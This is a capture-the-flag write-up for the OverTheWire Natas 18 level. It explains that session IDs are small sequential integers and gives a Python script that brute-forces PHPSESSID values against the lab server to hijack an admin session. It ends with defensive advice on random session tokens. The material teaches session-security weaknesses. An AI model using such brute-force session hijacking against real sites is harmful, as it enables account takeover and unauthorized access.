# Natas 18 → Level 19

## Level Task
Find the Natas 19 password by logging in as an admin, without having admin credentials.

## My Understanding
Looking at the source code, sessions are tracked by a numeric `PHPSESSID` value. There appears to be a specific, low-range session ID that was previously used by an admin and still carries elevated privileges server-side. Since valid session IDs are small sequential integers, brute-forcing through all of them should eventually land on the admin session.

## Solution
```python
import requests

url = "http://natas18.natas.labs.overthewire.org/index.php"
auth = ("natas18", "[CURRENT-LEVEL_PASSWORD]")

with requests.Session() as session:
    # Grab a baseline response first
    baseline = session.get(url, cookies={"PHPSESSID": "165"}, auth=auth, timeout=10).text

    for sid in range(1, 641):
        resp = session.get(
            url,
            cookies={"PHPSESSID": str(sid)},
            auth=auth,
            timeout=10,
        )

        # Print any response that differs from the regular-user baseline or mentions admin
        if resp.text != baseline or "admin flags set" in resp.text.lower():
            print(f"[+] PHPSESSID={sid} differed:")
            print(resp.text)
            print("-" * 40)
```

## Command Breakdown
- `url`, `auth` — target endpoint and current-level credentials.
- `with requests.Session() as session:` — reuses one HTTP session/connection for all attempts.
- `baseline = session.get(..., cookies={"PHPSESSID": "165"}, ...).text` — records what an ordinary, non-admin session response looks like for comparison.
- `for sid in range(1, 641):` — iterates through the plausible range of sequential session IDs.
- `resp = session.get(url, cookies={"PHPSESSID": str(sid)}, auth=auth, timeout=10)` — requests the page while forcing the `PHPSESSID` cookie to each candidate value.
- `if resp.text != baseline or "admin flags set" in resp.text.lower():` — flags any response that looks different from the normal baseline, or explicitly mentions admin access.
- `print(...)` — reports the matching session ID and the response body (which contains the password when found).

## Key Takeaways
- Small, sequential, guessable session identifiers are a serious session-fixation/hijacking risk.
- Session tokens must be long, random, and unpredictable (not simple incrementing integers).
- Comparing against a known "normal" baseline response is an effective way to spot anomalies during brute-forcing.